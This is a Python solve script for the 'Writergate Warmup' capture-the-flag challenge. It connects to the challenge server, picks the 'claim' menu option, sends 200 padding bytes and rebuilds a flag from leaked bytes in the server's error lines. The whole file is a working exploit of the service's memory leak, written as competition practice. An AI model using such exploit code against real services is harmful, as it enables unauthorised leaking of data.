#!/usr/bin/env python3

"""
Solve script for the Writergate Warmup challenge.

It connects to the remote service, triggers option 3 ("claim"),
collects the leaked bytes from "No such option \\x.." lines, and
reconstructs the flag.
"""

import re
import socket
from typing import List


HOST = "challs.glacierctf.com"  # Change to "localhost" for local testing
PORT = 13376
PAD = b"A" * 200                # Dummy input after choosing option 3


def recv_all(sock: socket.socket) -> bytes:
    """Receive all data from the socket until EOF."""
    chunks: List[bytes] = []
    while True:
        chunk = sock.recv(4096)
        if not chunk:
            break
        chunks.append(chunk)
    return b"".join(chunks)


def main() -> None:
    # 1) Connect to the remote service
    with socket.create_connection((HOST, PORT)) as s:
        # Read the initial menu (optional, but can be useful for debugging)
        banner = s.recv(1024)
        print(banner.decode("latin1", errors="ignore"))

        # 2) Send "3" to choose the claim option, then a long line of 'A's
        payload = b"3\n" + PAD + b"\n"
        s.sendall(payload)

        # 3) Read everything the server sends back
        data = recv_all(s)

    # Optional: print raw output for inspection
    print(data.decode("latin1", errors="ignore"))

    # 4) Extract bytes from "No such option \x.." lines
    text = data.decode("latin1", errors="ignore")
    leaked_bytes = [
        int(m.group(1), 16)
        for m in re.finditer(r"No such option \\x([0-9a-fA-F]{2})", text)
    ]

    flag = bytes(leaked_bytes)
    print("Flag:", flag.decode(errors="ignore"))


if __name__ == "__main__":
    main()

